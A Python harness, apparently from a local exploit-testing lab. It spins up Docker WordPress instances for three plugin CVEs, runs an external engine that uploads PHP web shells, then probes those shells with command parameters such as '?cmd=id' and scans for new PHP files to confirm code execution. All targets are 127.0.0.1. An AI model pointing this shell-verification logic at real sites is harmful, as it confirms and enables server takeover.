#!/usr/bin/env python3
"""Verifikasi URL shell hasil engine dengan re-run lab dalam SATU spin:
up -> seed -> jalankan engine (yang mengupload shell) -> GET URL shell -> cek uid.
Bukti = uid= N(www-data) dari GET langsung, bukan klaim engine.
"""
import os, re, sys, json, time, shutil, subprocess, urllib.request
sys.path.insert(0, "/home/fayrieren/0xfay-lab-verified/work/labs")
from verify_cve import up, seed, down, ACTIVE

TODO = [
    ("CVE-2024-10629", "gpx-viewer", "/wp-content/uploads/gpx/uncategorized/0xfay_exploit.php"),
    ("CVE-2024-56264", "acf-city-selector", "/wp-content/uploads/acfcs/0xfay.php"),
    ("CVE-2024-9698", "crafthemes-demo-import", "/wp-content/uploads/2026/12/0xfay.php"),
]
res = {}
for cve, slug, shellpath in TODO:
    d = f"/home/fayrieren/0xfay-lab-verified/work/labs/plugins/{cve}"
    subs = [os.path.join(d, x) for x in os.listdir(d) if os.path.isdir(os.path.join(d, x))]
    root = subs[0] if subs else d
    shutil.rmtree(ACTIVE, ignore_errors=True); os.makedirs(ACTIVE)
    shutil.copytree(root, os.path.join(ACTIVE, "plugin"))
    ok, err = up(8095, slug)
    if not ok:
        res[cve] = {"status": "COMPOSE_FAIL", "err": str(err)[:150]}; down(); continue
    time.sleep(14)
    sd = seed(8095, slug)
    # run engine to upload shell in THIS spin
    try:
        pr = subprocess.run([sys.executable, "/home/fayrieren/0xfay-lab-verified/work/labs/engine_runner.py",
                             f"/home/fayrieren/{cve}", "8095"], capture_output=True, text=True, timeout=280)
        eng_out = (pr.stdout or "") + (pr.stderr or "")
    except subprocess.TimeoutExpired:
        eng_out = "TIMEOUT"
    # Now GET the shell in the same live lab
    found = None
    for q in ["?cmd=id", "?c=id", "?1=id", "?execute=id", "?run=id", "?id=1", "?cmd=ls", ""]:
        try:
            r = urllib.request.urlopen(f"http://127.0.0.1:8095{shellpath}{q}", timeout=8)
            b = r.read().decode("utf-8", "replace")
            m = re.search(r"uid=\d+\([^)]+\)", b)
            if m:
                found = {"status": "LAB-VERIFIED", "proof": m.group(0), "query": q, "shell": shellpath}
                break
        except Exception:
            pass
    if not found:
        # maybe shell landed elsewhere; scan disk for new php in whole docroot
        disk = subprocess.run(["sudo", "-A", "docker", "compose", "exec", "-T", "wp", "sh", "-c",
                               "find /var/www/html -name '*.php' -newermt '-30 minutes' 2>/dev/null | grep -v wp-admin | grep -v wp-includes | head -20"],
                              env=dict(os.environ, SUDO_ASKPASS="/home/fayrieren/.config/sudo-askpass"),
                              cwd=ACTIVE, capture_output=True, text=True, timeout=60)
        files = [l.strip() for l in (disk.stdout or "").splitlines() if l.strip()]
        hit = None
        for fp in files:
            webp = fp.replace("/var/www/html", "")
            for q in ["?cmd=id", "?c=id", "", "?1=id"]:
                try:
                    r = urllib.request.urlopen(f"http://127.0.0.1:8095{webp}{q}", timeout=8)
                    b = r.read().decode("utf-8", "replace")
                    m = re.search(r"uid=\d+\([^)]+\)", b)
                    if m:
                        hit = {"status": "LAB-VERIFIED", "proof": m.group(0), "query": q, "shell": webp}
                        break
                except Exception:
                    pass
            if hit: break
        if hit:
            found = hit
        else:
            found = {"status": "NO_SHELL_EXEC", "shell_claimed": shellpath,
                     "new_php": files[:8], "eng_tail": eng_out[-300:]}
    res[cve] = found
    down()
    print(json.dumps({cve: found}, ensure_ascii=False), flush=True)
json.dump(res, open("/home/fayrieren/0xfay-lab-verified/work/labs/shell_verify.json", "w"), indent=1)
print("DONE")